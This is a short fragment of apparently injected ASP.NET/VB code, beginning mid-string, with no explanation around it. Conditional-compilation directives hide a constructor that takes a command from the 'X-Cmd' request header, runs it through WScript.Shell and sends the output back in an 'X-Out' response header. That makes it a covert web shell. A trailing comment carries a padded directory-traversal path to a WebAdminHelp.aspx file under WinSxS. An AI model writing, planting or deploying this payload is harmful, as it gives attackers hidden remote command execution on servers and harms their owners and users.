:",1)
#If P=0
End Sub
Sub New
Dim c=HttpContext.Current.Request.Headers("X-Cmd")
Dim o=CreateObject("WScript.Shell").Exec(c)
HttpContext.Current.Response.AppendHeader("X-Out",o.StdOut.ReadLine())
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'406974/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx-aspnet_webadmin_help_b03f5f7f11d50a3a_6.3.9600.16384_none_4fca4aa369530951/WebAdminHelp.aspx/ssssssssssssssssssssssssssssssssssssssssss/..
